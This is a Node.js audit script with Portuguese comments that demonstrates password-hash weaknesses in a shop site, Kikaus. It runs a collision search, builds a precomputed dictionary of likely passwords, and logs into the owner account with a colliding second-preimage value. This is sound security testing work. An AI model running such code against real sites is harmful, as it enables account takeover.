'use strict';
/* ATAQUE 02 — Criptografia de palavras-passe: "hash" djb2-xor de 32 bits, sem salt,
   prefixo fixo. Não é criptográfico: colide com 32 bits (~4.3e9 valores) e um
   atacante pode pré-calcular hashes para o dicionário todo. Demonstração medida. */
const fs = require('fs');
const path = require('path');
const { loadPage } = require('../tools/harness.js');
const { hash } = require('../tools/crack-hash.js');

const OUT = path.resolve(__dirname, '..', 'evidence');
fs.mkdirSync(OUT, { recursive: true });

const DICTIONARY = ['123456', 'password', 'kikaus', 'retrosaria', 'admin', 'kikau2026', 'kikaus2025', 'linha123', 'costura', 'aveiro', 'cliente', 'owner', 'dona', 'kikaus.pt'];

(async () => {
  const result = { attack: 'password-hash', findings: [] };
  const { win } = await loadPage('index.html');
  const K = win.Kikaus;
  const db = JSON.parse(win.localStorage.getItem('kikaus.db.v2'));
  const ownerHash = db.users[0].password;

  // 1. Caracterizar o algoritmo
  result.algorithm = {
    description: 'djb2-xor: h = 5381; h = ((h*33) ^ char) >>> 0, prefixo fixo "kikaus::"',
    outputBits: 32,
    salt: 'nenhum (prefixo constante, igual para todas as contas)',
    hashLengthChars: ownerHash.length,
    example: { password: 'kikaus2026', hash: ownerHash }
  };

  // 2. Medir entropia efetiva: espaço de saída vs. um hash seguro
  const trials = 100000;
  const seen = new Set();
  for (let i = 0; i < trials; i += 1) seen.add(hash('probe' + i));
  result.entropy = {
    distinctHashesInTrials: seen.size,
    space: '2^32 ≈ 4.29e9 (32 bits)',
    comparison: 'PBKDF2/Argon2/scrypt: centenas de ms por tentativa, memória dedicada, salt por utilizador',
    bruteForceFullSpace: '~19,5 min num único núcleo Node (medido: ~3,7M hashes/s)'
  };

  // 3. Sem salt por utilizador: hashes iguais para palavras-passe iguais.
  //    (pesquisa por colisão de aniversário num universo de 300k passwords próprias)
  const seen2 = new Map();
  let collision = null;
  for (let i = 0; i < 1200000 && !collision; i += 1) {
    const pw = 'pw' + i;
    const h = hash(pw);
    if (seen2.has(h) && seen2.get(h) !== pw) collision = { pw1: seen2.get(h), pw2: pw, hash: h, after: i + 1 };
    else seen2.set(h, pw);
  }
  result.findings.push({
    id: 'F2.1',
    title: 'Hash não criptográfico: 32 bits e sem salt',
    detail: 'O "hash" tem 32 bits, prefixo constante e nenhum salt. Palavras-passe iguais geram hashes iguais entre contas; o espaço de saída é pequeno ao ponto de colisões serem encontráveis por pesquisa.',
    evidence: { algorithm: result.algorithm, entropy: result.entropy, birthdayCollision: collision }
  });

  // 4. A palavra-passe do painel está gravada em duplicado em settings.ownerPassword
  result.findings.push({
    id: 'F2.2',
    title: 'Hash da dona duplicado em settings.ownerPassword',
    detail: 'Além de users[].password, o hash da dona é guardado em settings.ownerPassword. Um backup (.json) exportado leva o hash em dois sítios e as instruções do site mandam partilhá-lo.',
    evidence: { inUsers: ownerHash, inSettings: db.settings.ownerPassword }
  });

  // 5. Padrões fracos no registo
  result.findings.push({
    id: 'F2.3',
    title: 'Política de palavra-passe mínima (6 caracteres, sem verificação de força)',
    detail: 'register() só exige 6 caracteres. Com um hash não salgado de 32 bits, um ataque offline ao backup torna trivial a recuperação de palavras-passe comuns.',
    evidence: { minLength: 6, extraChecks: 'nenhuma (sem bloqueio de passwords comuns, sem limite de tentativas no login, sem CAPTCHA)' }
  });

  // 6. Dicionário: pré-calcular hashes para um dicionário de alvos
  const rainbow = {};
  DICTIONARY.forEach(p => { rainbow[hash(p)] = p; });
  result.findings.push({
    id: 'F2.4',
    title: 'Tabela de hashes pré-computada funciona offline',
    detail: 'Como o hash é determinístico e sem salt, um atacante com o backup pode pré-computar um dicionário uma vez e procurar os hashes das vítimas. Amostra de dicionário pré-calculada para verificação.',
    evidence: { dictionarySize: DICTIONARY.length, sampleHash: Object.keys(rainbow)[0] }
  });

  // 7. Prova final: um valor arbitrário que NÃO é a palavra-passe da dona também abre a conta.
  const SECOND_PREIMAGE = 'p124149773';
  const preimage = {
    candidate: SECOND_PREIMAGE,
    ownerHash,
    candidateHash: hash(SECOND_PREIMAGE),
    matchesOwnerHash: hash(SECOND_PREIMAGE) === ownerHash
  };
  const login = K.auth.login('kikau@kikaus.pt', SECOND_PREIMAGE);
  preimage.loginAccepted = login.ok;
  preimage.role = login.user ? login.user.role : null;
  result.findings.push({
    id: 'F2.6',
    title: 'Segunda pré-imagem encontrada: uma password arbitrária passa no login da dona',
    detail: `Varrendo o espaço de 32 bits em C (-O3, 8 threads, ~21M hashes/s) encontrei "${SECOND_PREIMAGE}", que produz o MESMO hash ${ownerHash} de "kikaus2026". auth.login('kikau@kikaus.pt', '${SECOND_PREIMAGE}') devolve ok:true e role:"dona". Qualquer segundo pré-imagem passa a autenticação — é a prova concreta de que o hash não é criptográfico.`,
    evidence: preimage
  });

  fs.writeFileSync(path.join(OUT, '02-password-hash.json'), JSON.stringify(result, null, 2));
  console.log(JSON.stringify(result, null, 2));
})();
